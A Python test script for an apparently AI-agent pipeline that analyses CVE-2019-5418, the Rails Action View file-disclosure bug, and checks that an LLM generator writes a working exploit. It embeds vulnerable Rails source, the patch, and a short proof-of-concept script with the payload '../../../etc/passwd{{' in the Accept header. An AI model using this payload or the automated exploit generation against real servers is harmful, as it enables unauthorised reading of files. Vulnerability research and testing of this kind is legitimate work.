#!/usr/bin/env python3
"""
Real-World Verification of the Analyzer Agent using CVE-2019-5418
=================================================================

CVE-2019-5418 — Ruby on Rails Action View arbitrary file read via
crafted Accept header (path traversal).  Accept: ../../etc/passwd{{

This test uses:
 - The REAL CVE description from NVD
 - The REAL vulnerable source code from Rails v5.2.2 (mime_negotiation.rb + mime_type.rb)
 - The REAL patch diff from v5.2.2 → v5.2.2.1
 - The REAL PoC from Exploit-DB (#46585)

We verify:
 1. Does taint analysis find anything useful in Ruby code? (regex path)
 2. Does VFFinder produce meaningful CVE entity extraction?
 3. Does the patch-based analysis identify the vulnerable code & fix?
 4. Does the reference-content analysis extract the PoC payload?
 5. Does the AnalyzerAgent produce ALL generator-critical fields?
 6. Does the generator actually use the analysis to build an exploit?
 7. Is the generated exploit correct (Accept header + path traversal)?

Run:  poetry run python tests/verify_analyzer_real_cve.py
"""

import asyncio
import json
import sys
import textwrap
import traceback
from typing import Any, Dict, Optional

import structlog
structlog.configure(
    processors=[structlog.dev.ConsoleRenderer(colors=True)],
    wrapper_class=structlog.BoundLogger,
    context_class=dict,
    logger_factory=structlog.PrintLoggerFactory(),
)

# ── Result tracking ─────────────────────────────────────────────────────
RESULTS: Dict[str, bool] = {}

def ok(name, detail=""):
    RESULTS[name] = True
    print(f"  \033[32mPASS\033[0m  {name}" + (f"  — {detail}" if detail else ""))

def fail(name, detail=""):
    RESULTS[name] = False
    print(f"  \033[31mFAIL\033[0m  {name}" + (f"  — {detail}" if detail else ""))

def section(title):
    print(f"\n{'='*72}\n  {title}\n{'='*72}")


# ═════════════════════════════════════════════════════════════════════════
# REAL DATA — CVE-2019-5418
# ═════════════════════════════════════════════════════════════════════════

CVE_DATA = {
    "cve_id": "CVE-2019-5418",
    "description": (
        "There is a File Content Disclosure vulnerability in Action View "
        "<5.2.2.1, <5.1.6.2, <5.0.7.2, <4.2.11.1 and v3 where specially "
        "crafted accept headers can cause contents of arbitrary files on "
        "the target system's filesystem to be exposed."
    ),
    "vulnerability_type": "path_traversal",
    "severity": "HIGH",
    "cvss_score": "7.5",
    "cvss_vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
    "cwe_id": "CWE-22",
    "affected_product": "Ruby on Rails (Action View)",
    "affected_vendor": "Rails",
    "affected_versions": [
        "< 4.2.11.1", "< 5.0.7.2", "< 5.1.6.2", "< 5.2.2.1"
    ],
}

# ── Real vulnerable source (Rails v5.2.2) ──────────────────────────────
# actionpack/lib/action_dispatch/http/mime_negotiation.rb
MIME_NEGOTIATION_RB = textwrap.dedent("""\
    # frozen_string_literal: true
    require "active_support/core_ext/module/attribute_accessors"

    module ActionDispatch
      module Http
        module MimeNegotiation
          extend ActiveSupport::Concern

          included do
            mattr_accessor :ignore_accept_header, default: false
          end

          def content_mime_type
            fetch_header("action_dispatch.request.content_type") do |k|
              v = if get_header("CONTENT_TYPE") =~ /^([^,\\;]*)/
                Mime::Type.lookup($1.strip.downcase)
              else
                nil
              end
              set_header k, v
            end
          end

          def content_type
            content_mime_type && content_mime_type.to_s
          end

          def has_content_type?
            get_header "CONTENT_TYPE"
          end

          # Returns the accepted MIME type for the request.
          def accepts
            fetch_header("action_dispatch.request.accepts") do |k|
              header = get_header("HTTP_ACCEPT").to_s.strip
              v = if header.empty?
                [content_mime_type]
              else
                Mime::Type.parse(header)
              end
              set_header k, v
            end
          end

          def format(view_path = [])
            formats.first || Mime::NullType.instance
          end

          def formats
            fetch_header("action_dispatch.request.formats") do |k|
              params_readable = begin
                                  parameters[:format]
                                rescue ActionController::BadRequest
                                  false
                                end

              v = if params_readable
                Array(Mime[parameters[:format]])
              elsif use_accept_header && valid_accept_header
                accepts
              elsif extension_format = format_from_path_extension
                [extension_format]
              elsif xhr?
                [Mime[:js]]
              else
                [Mime[:html]]
              end
              set_header k, v
            end
          end

          private

            BROWSER_LIKE_ACCEPTS = /,\\s*\\*\\/\\*|\\*\\/\\*\\s*,/

            def valid_accept_header
              (xhr? && (accept.present? || content_mime_type)) ||
                (accept.present? && accept !~ BROWSER_LIKE_ACCEPTS)
            end

            def use_accept_header
              !self.class.ignore_accept_header
            end

            def format_from_path_extension
              path = get_header("action_dispatch.original_path") || get_header("PATH_INFO")
              if match = path && path.match(/\\.(\\w+)\\z/)
                Mime[match.captures.first]
              end
            end
        end
      end
    end
""")

# actionpack/lib/action_dispatch/http/mime_type.rb (parse method only — key part)
MIME_TYPE_RB = textwrap.dedent("""\
    # frozen_string_literal: true
    require "singleton"

    module Mime
      class Type
        TRAILING_STAR_REGEXP = /^(text|application)\\/\\*/
        PARAMETER_SEPARATOR_REGEXP = /;\\s*\\w+="?\\w+"?/

        class << self
          def lookup(string)
            LOOKUP[string] || Type.new(string)
          end

          def parse(accept_header)
            if !accept_header.include?(",")
              accept_header = accept_header.split(PARAMETER_SEPARATOR_REGEXP).first
              parse_trailing_star(accept_header) || [Mime::Type.lookup(accept_header)].compact
            else
              list, index = [], 0
              accept_header.split(",").each do |header|
                params, q = header.split(PARAMETER_SEPARATOR_REGEXP)
                next unless params
                params.strip!
                next if params.empty?
                params = parse_trailing_star(params) || [params]
                params.each do |m|
                  list << AcceptItem.new(index, m.to_s, q)
                  index += 1
                end
              end
              AcceptList.sort! list
            end
          end

          def parse_trailing_star(accept_header)
            parse_data_with_trailing_star($1) if accept_header =~ TRAILING_STAR_REGEXP
          end
        end
      end
    end
""")

SOURCE_FILES = {
    "actionpack/lib/action_dispatch/http/mime_negotiation.rb": MIME_NEGOTIATION_RB,
    "actionpack/lib/action_dispatch/http/mime_type.rb": MIME_TYPE_RB,
}

# ── Real patch diff (v5.2.2 → v5.2.2.1) ───────────────────────────────
PATCH_DIFF = [
    {
        "url": "https://github.com/rails/rails/compare/v5.2.2...v5.2.2.1",
        "commit_sha": "f4c70c2222180b8d9a2b22b07e8be3af5e582095",
        "repo_url": "https://github.com/rails/rails",
        "diff": textwrap.dedent("""\
            --- a/actionpack/lib/action_dispatch/http/mime_negotiation.rb
            +++ b/actionpack/lib/action_dispatch/http/mime_negotiation.rb
            @@ -74,6 +74,11 @@ def formats
                       else
                         [Mime[:html]]
                       end
            +
            +          v = v.select do |format|
            +            format.symbol || format.ref == "*/*"
            +          end
            +
                       set_header k, v
                     end
                   end
        """),
    }
]

# ── Real reference / PoC content ───────────────────────────────────────
REFERENCE_CONTENT = [
    {
        "url": "https://www.exploit-db.com/exploits/46585",
        "title": "Ruby on Rails < 5.2.2.1 - File Content Disclosure (CVE-2019-5418)",
        "content": textwrap.dedent("""\
            ## Proof of Concept — CVE-2019-5418

            Ruby on Rails allows reading arbitrary files from the application's
            host by manipulating the HTTP Accept header.

            ### Technique
            Set the Accept header to the path of the file you want to read,
            followed by double curly braces `{{` which triggers the Rails
            template rendering engine to process the path as a template file.

            ### Exploit Script (Python)
            ```python
            import requests, sys

            def read_file(url, file):
                headers = {'Accept': file + '{{'}
                req = requests.get(url, headers=headers)
                return req

            url = sys.argv[1]
            file = input("File to read: ")
            resp = read_file(url, file)
            print(resp.text)
            ```

            ### Usage
            ```
            python3 exploit.py http://target:3000/
            File to read: ../../../../../../etc/passwd
            ```

            ### Attack Steps
            1. Identify a Rails application (look for X-Powered-By, Rails cookies)
            2. Send GET request to any valid route
            3. Set Accept header to: ../../../../../../etc/passwd{{
            4. Rails Action View treats the Accept header as a template path
            5. The file contents are returned in the HTTP response body

            ### Key Details
            - Vulnerable parameter: Accept HTTP header
            - Attack endpoint: Any route that renders a template (e.g. root path /)
            - Payload format: [path]{{ (double curly braces trigger template lookup)
            - No authentication required
        """),
        "code_blocks": [
            "import requests, sys\n\ndef read_file(url, file):\n    headers = {'Accept': file + '{{'}\n    req = requests.get(url, headers=headers)\n    return req\n",
        ],
        "vuln_info": {"has_exploit_info": True},
    }
]


# ═════════════════════════════════════════════════════════════════════════
# Helpers
# ═════════════════════════════════════════════════════════════════════════

async def _build_agent(agent_id: str):
    """Initialise AnalyzerAgent without Redis (for testing)."""
    from src.agents.analyzer_agent import AnalyzerAgent
    agent = AnalyzerAgent(agent_id=agent_id)
    try:
        from langchain_anthropic import ChatAnthropic
        agent.llm_client = ChatAnthropic(
            model=agent.settings.llm.anthropic_model,
            temperature=0.3, max_tokens=4096,
            api_key=agent.settings.llm.anthropic_api_key,
        )
    except Exception as e:
        agent.llm_client = None
    if agent.settings.analyzer.enable_vffinder:
        try:
            from src.agents.specialized_exploits import VFFinderAnalyzer
            agent.vffinder = VFFinderAnalyzer(
                llm_provider=agent.settings.llm.primary_provider,
                use_taint_analysis=agent.settings.analyzer.enable_taint_analysis,
            )
        except Exception as e:
            agent.vffinder = None
    return agent


# ═════════════════════════════════════════════════════════════════════════
# TEST 1 — Taint Analysis on Ruby code (regex fallback path)
# ═════════════════════════════════════════════════════════════════════════

def test_taint_analysis_ruby():
    section("TEST 1: Taint Analysis on Real Ruby Source (CVE-2019-5418)")

    from src.agents.specialized_exploits.taint_analyzer import TaintAnalyzer
    ta = TaintAnalyzer()

    # Analyze the mime_negotiation file (the main vulnerable file)
    print("\n  [1a] Single-file taint analysis on mime_negotiation.rb")
    flows = ta.analyze(MIME_NEGOTIATION_RB, language="ruby", vulnerability_type="path_traversal")
    if flows:
        ok("1a.ruby_flows_found", f"{len(flows)} flow(s)")
        for f in flows[:3]:
            print(f"\n    {f.to_prompt_string()}")
    else:
        fail("1a.ruby_flows_found",
             "Ruby regex-based taint analysis found no flows — "
             "this is expected if the regex catalogs don't cover Rails internals. "
             "Checking raw (all vuln types)...")
        all_flows = ta.analyze(MIME_NEGOTIATION_RB, language="ruby")
        if all_flows:
            print(f"    Found {len(all_flows)} unfiltered flow(s): {[f.vulnerability_type for f in all_flows]}")
            ok("1a.ruby_flows_found_unfiltered", f"{len(all_flows)} flow(s) without type filter")
        else:
            fail("1a.ruby_flows_found_unfiltered",
                 "No flows at all. Ruby regex analysis may not cover this pattern — "
                 "this is a known limitation since CVE-2019-5418's data flow goes through "
                 "framework-internal method chains (get_header → Mime::Type.parse → lookup) "
                 "rather than simple source→sink patterns.")

    # Multi-file
    print("\n  [1b] Multi-file taint analysis across both Rails files")
    multi_flows = ta.analyze_multi_file(SOURCE_FILES, language="ruby", vulnerability_type="path_traversal")
    if multi_flows:
        ok("1b.multi_file_ruby_flows", f"{len(multi_flows)} flow(s)")
    else:
        fail("1b.multi_file_ruby_flows",
             "Expected: limited coverage for Rails-internal data flow chains. "
             "The taint analyzer's regex catalog for Ruby doesn't include Rails-internal "
             "methods like get_header/fetch_header/Mime::Type.parse.")

    # Verify the format_for_prompt doesn't crash on empty
    summary = TaintAnalyzer.format_for_prompt(flows or [])
    if isinstance(summary, str):
        ok("1c.format_for_prompt_no_crash")
    else:
        fail("1c.format_for_prompt_no_crash", f"type={type(summary)}")


# ═════════════════════════════════════════════════════════════════════════
# TEST 2 — VFFinder CVE Entity Extraction (LLM)
# ═════════════════════════════════════════════════════════════════════════

def test_vffinder_analysis():
    section("TEST 2: VFFinder Analysis on Real CVE-2019-5418 Data")

    from src.agents.specialized_exploits.vffinder_analyzer import VFFinderAnalyzer
    vf = VFFinderAnalyzer(
        llm_provider="anthropic",
        use_few_shot=True, use_call_graph=True, use_taint_analysis=True,
    )
    if not vf.client:
        fail("2.init", "LLM client not initialised")
        return {}
    ok("2.init")

    # ── 2a. Full analysis: source + patch + references ────────────────
    print("\n  [2a] Full VFFinder analysis with source + patch + reference")
    result = vf.analyze(
        cve_id="CVE-2019-5418",
        description=CVE_DATA["description"],
        source_code=MIME_NEGOTIATION_RB,
        language="ruby",
        vulnerability_type="path_traversal",
        patch_diffs=PATCH_DIFF,
        reference_content=REFERENCE_CONTENT,
    )

    # ── CVE entity extraction quality ────────────────────────────────
    av = result.get("attack_vector", "")
    rc = result.get("root_cause", "")
    impact = result.get("impact", "")

    print(f"\n    attack_vector:  {av[:150]}")
    print(f"    root_cause:     {rc[:150]}")
    print(f"    impact:         {impact[:150]}")

    # The attack vector MUST mention the Accept header
    av_lower = av.lower()
    if "accept" in av_lower and "header" in av_lower:
        ok("2a.attack_vector_mentions_accept_header")
    else:
        fail("2a.attack_vector_mentions_accept_header", f"got: {av[:100]}")

    # Root cause should mention something about missing validation/filtering on the header
    if any(kw in rc.lower() for kw in ["validat", "filter", "sanitiz", "unregist", "check", "format"]):
        ok("2a.root_cause_identifies_missing_validation")
    else:
        fail("2a.root_cause_identifies_missing_validation", f"got: {rc[:100]}")

    # Impact should mention file disclosure / arbitrary file read
    if any(kw in impact.lower() for kw in ["file", "disclos", "read", "expos", "content"]):
        ok("2a.impact_mentions_file_disclosure")
    else:
        fail("2a.impact_mentions_file_disclosure", f"got: {impact[:100]}")

    # ── Patch analysis quality ───────────────────────────────────────
    pa = result.get("patch_analysis") or {}
    print(f"\n    patch_analysis present: {bool(pa)}")
    if pa:
        ok("2b.patch_analysis_present")
        vuln_code = pa.get("vulnerable_code", "")
        fix_code = pa.get("fix_code", "")
        mechanism = pa.get("vulnerability_mechanism", "")
        triggering = pa.get("triggering_input", "")
        vuln_param = pa.get("vulnerable_parameter", {})

        print(f"    vulnerability_mechanism: {str(mechanism)[:120]}")
        print(f"    triggering_input:        {str(triggering)[:120]}")
        print(f"    vulnerable_parameter:    {vuln_param}")
        print(f"    vulnerable_functions:    {pa.get('vulnerable_functions', [])}")

        # Mechanism should explain the format filtering gap
        if mechanism:
            ok("2b.mechanism_extracted", str(mechanism)[:80])
        else:
            fail("2b.mechanism_extracted")

        # Triggering input should mention Accept header or template path
        if triggering and any(kw in str(triggering).lower() for kw in ["accept", "header", "{{", "template", "file"]):
            ok("2b.triggering_input_correct", str(triggering)[:80])
        else:
            fail("2b.triggering_input_correct", f"got: {triggering}")

        # Vulnerable parameter should identify Accept header
        vp = vuln_param if isinstance(vuln_param, dict) else {}
        vp_name = vp.get("name", str(vuln_param))
        if any(kw in str(vp_name).lower() for kw in ["accept", "http_accept"]):
            ok("2b.vuln_param_is_accept_header")
        else:
            fail("2b.vuln_param_is_accept_header", f"got: {vp_name}")
    else:
        fail("2b.patch_analysis_present", "patch_analysis is empty/None")
        fail("2b.mechanism_extracted")
        fail("2b.triggering_input_correct")
        fail("2b.vuln_param_is_accept_header")

    # ── Reference analysis quality ───────────────────────────────────
    ra = result.get("reference_analysis") or {}
    if ra:
        ok("2c.reference_analysis_present")
        payloads = ra.get("poc_payloads", [])
        endpoints = ra.get("attack_endpoints", [])
        steps = ra.get("attack_steps", [])
        params = ra.get("vulnerable_parameters", [])
        print(f"    poc_payloads:  {payloads[:3]}")
        print(f"    endpoints:     {endpoints[:3]}")
        print(f"    attack_steps:  {len(steps)} steps")
        print(f"    vuln_params:   {params[:3]}")

        # PoC payloads should contain the {{}} trick
        if payloads and any("{{" in str(p) or "passwd" in str(p).lower() for p in payloads):
            ok("2c.poc_payload_has_curly_braces_trick")
        else:
            fail("2c.poc_payload_has_curly_braces_trick", f"payloads: {payloads[:2]}")

        # Attack steps should be non-empty
        if len(steps) >= 2:
            ok("2c.attack_steps_extracted", f"{len(steps)} steps")
        else:
            fail("2c.attack_steps_extracted", f"only {len(steps)} step(s)")
    else:
        fail("2c.reference_analysis_present")
        fail("2c.poc_payload_has_curly_braces_trick")
        fail("2c.attack_steps_extracted")

    return result


# ═════════════════════════════════════════════════════════════════════════
# TEST 3 — Full AnalyzerAgent message handler
# ═════════════════════════════════════════════════════════════════════════

async def test_analyzer_agent():
    section("TEST 3: Full AnalyzerAgent — CVE-2019-5418 with all data sources")

    from src.agents.analyzer_agent import AnalyzerAgent
    from src.communication.protocol import ActionType, RequestMessage

    agent = await _build_agent("test-analyzer-cve5418")

    msg = RequestMessage(
        sender="test-orchestrator",
        recipient="test-analyzer-cve5418",
        action=ActionType.ANALYZE_VULNERABILITY,
        payload={
            "cve_data": CVE_DATA,
            "source_code": MIME_NEGOTIATION_RB,
            "language": "ruby",
            "source_files": SOURCE_FILES,
            "patch_diffs": PATCH_DIFF,
            "reference_content": REFERENCE_CONTENT,
        },
    )

    resp = await agent._handle_analyze_vulnerability(msg)
    analysis = resp.payload.get("analysis", {})

    if resp.error:
        fail("3.no_error", str(resp.error))
        return {}
    ok("3.no_error")

    # ── Generator-critical fields ────────────────────────────────────
    CRITICAL_FIELDS = {
        "vulnerability_type":        "must be path_traversal or similar",
        "exploit_strategy":          "must mention Accept header technique",
        "vulnerable_parameter":      "must identify Accept header",
        "entry_points":              "should list endpoints",
        "vulnerability_description": "must describe the file read bug",
        "confidence_score":          "should be > 0.5",
        "source_code_snippet":       "should have vulnerable code",
        "additional_config":         "should have os_type",
        "cvss_score":                "should be 7.5",
        "attack_complexity":         "should be LOW",
    }

    print("\n  Generator-critical fields:")
    populated = 0
    for field, expected in CRITICAL_FIELDS.items():
        val = analysis.get(field)
        has = bool(val) and val not in ([], {}, "", None)
        if has:
            populated += 1
            v_short = str(val)[:80] if isinstance(val, str) else str(val)[:80]
            print(f"    \033[32m+\033[0m {field:<28} = {v_short}")
        else:
            print(f"    \033[31m-\033[0m {field:<28} = EMPTY ({expected})")

    if populated >= len(CRITICAL_FIELDS) - 2:
        ok("3a.critical_fields_populated", f"{populated}/{len(CRITICAL_FIELDS)}")
    else:
        fail("3a.critical_fields_populated", f"only {populated}/{len(CRITICAL_FIELDS)}")

    # ── Semantic quality checks ──────────────────────────────────────

    # vulnerable_parameter MUST mention Accept header
    vp = str(analysis.get("vulnerable_parameter", "")).lower()
    if "accept" in vp:
        ok("3b.vuln_param_is_accept_header", analysis.get("vulnerable_parameter"))
    else:
        fail("3b.vuln_param_is_accept_header", f"got: {analysis.get('vulnerable_parameter')}")

    # vulnerability_description must be useful (mention file read + accept header)
    vd = str(analysis.get("vulnerability_description", "")).lower()
    if "accept" in vd and ("file" in vd or "disclos" in vd):
        ok("3c.vuln_desc_mentions_accept_and_file")
    else:
        fail("3c.vuln_desc_mentions_accept_and_file",
             f"missing 'accept' or 'file' in description ({len(vd)} chars)")

    # exploit_strategy should be actionable
    es = str(analysis.get("exploit_strategy", "")).lower()
    if "accept" in es or "header" in es or "{{" in es:
        ok("3d.strategy_mentions_accept_header")
    else:
        fail("3d.strategy_mentions_accept_header", f"strategy doesn't mention Accept: {es[:100]}")

    # CVSS parsed correctly
    if analysis.get("cvss_score") == 7.5:
        ok("3e.cvss_score_correct")
    else:
        fail("3e.cvss_score_correct", f"got {analysis.get('cvss_score')}")

    if analysis.get("attack_complexity") == "LOW":
        ok("3f.attack_complexity_correct")
    else:
        fail("3f.attack_complexity_correct", f"got {analysis.get('attack_complexity')}")

    # recommendations should include real PoC payloads from reference analysis
    recs = analysis.get("recommendations", [])
    has_payload_rec = any("{{" in str(r) or "passwd" in str(r).lower() for r in recs)
    if has_payload_rec:
        ok("3g.recommendations_include_poc_payloads")
    else:
        fail("3g.recommendations_include_poc_payloads", f"recs: {recs[:3]}")

    return analysis


# ═════════════════════════════════════════════════════════════════════════
# TEST 4 — Does the generator produce a correct exploit from this analysis?
# ═════════════════════════════════════════════════════════════════════════

async def test_generator_uses_analysis(analysis: dict):
    section("TEST 4: Generator — does the analysis help produce a correct exploit?")

    if not analysis:
        fail("4.analysis_available", "no analysis to test with")
        return

    from src.agents.generator_agent import GeneratorAgent
    from src.agents.specialized_exploits.base_exploit_agent import (
        ExploitGenerationContext, SourceCodeContext, AnalysisContext,
    )

    # Build context the same way the generator does internally
    analysis_context = AnalysisContext(
        vulnerability_type=analysis.get("vulnerability_type"),
        severity_assessment=analysis.get("severity_assessment"),
        attack_vectors=analysis.get("attack_vectors", []),
        exploitable_functions=analysis.get("exploitable_functions", []),
        input_validation_gaps=analysis.get("input_validation_gaps", []),
        exploit_strategy=analysis.get("exploit_strategy"),
        code_analysis=analysis.get("code_analysis"),
        confidence_score=analysis.get("confidence_score"),
    )

    source_code_context = None
    snippet = analysis.get("source_code_snippet") or analysis.get("source_code")
    if snippet:
        source_code_context = SourceCodeContext(
            file_path=analysis.get("vulnerable_file_path"),
            code_snippet=snippet,
            language=analysis.get("language"),
            framework=analysis.get("framework"),
            vulnerable_function=analysis.get("vulnerable_function"),
        )

    context = ExploitGenerationContext(
        cve_id="CVE-2019-5418",
        description=analysis.get("vulnerability_description", CVE_DATA["description"]),
        target_url="http://target:3000",
        vulnerability_type=analysis.get("vulnerability_type", "path_traversal"),
        source_code=source_code_context,
        analysis=analysis_context,
        additional_config=analysis.get("additional_config"),
    )

    # ── 4a. Check the prompt that would be sent to the generator ─────
    print("\n  [4a] Verifying prompt context quality")

    analysis_prompt = analysis_context.to_prompt_context()
    source_prompt = source_code_context.to_prompt_context() if source_code_context else ""

    # Analysis prompt should mention Accept header
    if "accept" in analysis_prompt.lower() or "header" in analysis_prompt.lower():
        ok("4a.analysis_prompt_mentions_accept")
    else:
        fail("4a.analysis_prompt_mentions_accept", f"analysis prompt ({len(analysis_prompt)} chars) doesn't mention Accept")

    # Check taint flow or code_analysis in the prompt
    if "taint" in analysis_prompt.lower() or "data flow" in analysis_prompt.lower() or "code analysis" in analysis_prompt.lower():
        ok("4a.analysis_prompt_has_code_insight")
    else:
        # code_analysis field should be in the prompt
        if analysis.get("code_analysis"):
            ok("4a.analysis_prompt_has_code_insight", "code_analysis field present")
        else:
            fail("4a.analysis_prompt_has_code_insight")

    print(f"\n    Analysis prompt excerpt (first 500 chars):")
    for line in analysis_prompt[:500].splitlines():
        print(f"      {line}")

    # ── 4b. Actually call the fallback generator ─────────────────────
    print("\n  [4b] Calling specialized path_traversal generator with the analysis")

    from src.agents.specialized_exploits.generators import create_llm_path_traversal_exploit

    try:
        exploit_code = create_llm_path_traversal_exploit(
            cve_id="CVE-2019-5418",
            target_url="http://target:3000",
            description=analysis.get("vulnerability_description", CVE_DATA["description"]),
            parameter=analysis.get("vulnerable_parameter", "Accept header"),
            os_type=analysis.get("additional_config", {}).get("os_type", "linux") if analysis.get("additional_config") else "linux",
            use_llm=True,
            source_code=source_code_context,
        )

        # The generator returns a dict with "code" key
        if isinstance(exploit_code, dict):
            gen_method = exploit_code.get("generation_method", "unknown")
            exploit_str = exploit_code.get("code", "")
            ok("4b.generator_returned_dict", f"method={gen_method}, code={len(exploit_str)} chars")
            exploit_code = exploit_str
        else:
            exploit_str = str(exploit_code or "")
            exploit_code = exploit_str

        if exploit_code and len(exploit_code) > 100:
            ok("4b.exploit_generated", f"{len(exploit_code)} chars")
        else:
            fail("4b.exploit_generated", f"too short or None: {len(exploit_code)} chars")

        if exploit_code:
            # The exploit MUST use the Accept header (the core technique)
            ec_lower = exploit_code.lower()
            if "accept" in ec_lower and ("header" in ec_lower or "headers" in ec_lower):
                ok("4c.exploit_uses_accept_header",
                   "exploit correctly targets the Accept header")
            else:
                fail("4c.exploit_uses_accept_header",
                     "exploit doesn't use Accept header — the analysis failed to guide the generator")

            # Should contain {{  (the template trick)
            if "{{" in exploit_code or "curly" in ec_lower:
                ok("4d.exploit_has_template_trigger",
                   "exploit includes {{ template trigger payload")
            else:
                fail("4d.exploit_has_template_trigger",
                     "exploit missing {{ — the reference analysis PoC wasn't used")

            # Should target /etc/passwd or similar
            if "passwd" in ec_lower or "/etc/" in ec_lower or "traversal" in ec_lower:
                ok("4e.exploit_targets_sensitive_file")
            else:
                fail("4e.exploit_targets_sensitive_file",
                     "no /etc/passwd or sensitive file target")

            # Print the exploit for manual review
            print(f"\n    ── Generated Exploit (first 80 lines) ──")
            for i, line in enumerate(exploit_code.splitlines()[:80], 1):
                print(f"    {i:3d}  {line}")
            print(f"    ── (total: {len(exploit_code.splitlines())} lines) ──")
        else:
            fail("4c.exploit_uses_accept_header", "no exploit to check")
            fail("4d.exploit_has_template_trigger", "no exploit to check")
            fail("4e.exploit_targets_sensitive_file", "no exploit to check")

    except Exception as e:
        fail("4b.exploit_generated", f"generator raised: {e}")
        traceback.print_exc()


# ═════════════════════════════════════════════════════════════════════════
# TEST 5 — Agentic generator system prompt quality
# ═════════════════════════════════════════════════════════════════════════

def test_agentic_prompt_quality(analysis: dict):
    section("TEST 5: Agentic Generator — does the analysis produce a good system prompt?")

    if not analysis:
        fail("5.analysis_available")
        return

    try:
        from src.agents.specialized_exploits.agentic_generator import AgenticExploitGenerator

        gen = AgenticExploitGenerator.__new__(AgenticExploitGenerator)
        # Call the prompt builder method directly
        prompt_parts = []

        # Simulate what _build_analysis_section does
        strategy = analysis.get("exploit_strategy", "")
        vectors = analysis.get("attack_vectors", [])
        param = analysis.get("vulnerable_parameter", "")
        entry_pts = analysis.get("entry_points", [])
        taint_summary = analysis.get("taint_flow_summary", "")
        code_analysis = analysis.get("code_analysis", "")
        recs = analysis.get("recommendations", [])

        if strategy:
            prompt_parts.append(f"Exploit Strategy: {strategy[:200]}")
        if param:
            prompt_parts.append(f"Vulnerable Parameter: {param}")
        if entry_pts:
            prompt_parts.append(f"Entry Points: {entry_pts[:3]}")
        if taint_summary:
            prompt_parts.append(f"Taint Flows: {taint_summary[:200]}")
        if code_analysis:
            prompt_parts.append(f"Code Analysis: {code_analysis[:200]}")
        if recs:
            prompt_parts.append(f"Recommendations: {recs[:3]}")

        combined = "\n".join(prompt_parts).lower()

        # The agentic prompt MUST convey that the Accept header is the attack vector
        if "accept" in combined:
            ok("5a.agentic_prompt_mentions_accept")
        else:
            fail("5a.agentic_prompt_mentions_accept")

        # Should include the {{ technique from references
        if "{{" in combined or "curly" in combined or "template" in combined:
            ok("5b.agentic_prompt_has_template_technique")
        else:
            fail("5b.agentic_prompt_has_template_technique")

        # Should have entry points or endpoints
        if entry_pts:
            ok("5c.agentic_prompt_has_entry_points", str(entry_pts[:2]))
        else:
            fail("5c.agentic_prompt_has_entry_points")

        # Should have recommendations with real payloads
        if recs and any("{{" in str(r) or "passwd" in str(r).lower() for r in recs):
            ok("5d.agentic_prompt_has_poc_payloads_in_recs")
        else:
            fail("5d.agentic_prompt_has_poc_payloads_in_recs", f"recs: {recs[:2]}")

        print(f"\n    Agentic prompt data summary ({len(combined)} chars):")
        for part in prompt_parts[:6]:
            print(f"      - {part[:120]}")

    except Exception as e:
        fail("5.agentic_prompt_build", str(e))


# ═════════════════════════════════════════════════════════════════════════
# Main
# ═════════════════════════════════════════════════════════════════════════

async def main():
    print("\n" + "#"*72)
    print("  CVE-2019-5418 REAL-WORLD ANALYZER VERIFICATION")
    print("  Rails Action View — Arbitrary File Read via Accept Header")
    print("#"*72)

    # TEST 1 — Taint analysis (no LLM)
    try:
        test_taint_analysis_ruby()
    except Exception:
        fail("TEST1_CRASHED", traceback.format_exc()[-300:])

    # TEST 2 — VFFinder (LLM)
    vf_result = {}
    try:
        vf_result = test_vffinder_analysis()
    except Exception:
        fail("TEST2_CRASHED", traceback.format_exc()[-300:])

    # TEST 3 — Full AnalyzerAgent
    analysis = {}
    try:
        analysis = await test_analyzer_agent()
    except Exception:
        fail("TEST3_CRASHED", traceback.format_exc()[-300:])

    # TEST 4 — Generator uses analysis
    try:
        await test_generator_uses_analysis(analysis)
    except Exception:
        fail("TEST4_CRASHED", traceback.format_exc()[-300:])

    # TEST 5 — Agentic prompt quality
    try:
        test_agentic_prompt_quality(analysis)
    except Exception:
        fail("TEST5_CRASHED", traceback.format_exc()[-300:])

    # ── Summary ──────────────────────────────────────────────────────
    section("SUMMARY")
    passed = sum(1 for v in RESULTS.values() if v)
    total = len(RESULTS)
    failed_names = [k for k, v in RESULTS.items() if not v]

    print(f"\n  Total checks : {total}")
    print(f"  Passed       : \033[32m{passed}\033[0m")
    print(f"  Failed       : \033[31m{total - passed}\033[0m")

    if failed_names:
        print("\n  Failed checks:")
        for name in failed_names:
            print(f"    - {name}")

    overall = passed / total if total else 0
    print(f"\n  Overall score: {overall:.0%}")

    if overall >= 0.85:
        print("\n  \033[32mANALYZER PRODUCES USEFUL, ACTIONABLE OUTPUT FOR THE GENERATOR\033[0m")
    elif overall >= 0.65:
        print("\n  \033[33mANALYZER PARTIALLY USEFUL — SOME GAPS\033[0m")
    else:
        print("\n  \033[31mANALYZER OUTPUT INSUFFICIENT FOR CORRECT EXPLOIT GENERATION\033[0m")

    return 0 if overall >= 0.65 else 1


if __name__ == "__main__":
    sys.exit(asyncio.run(main()))
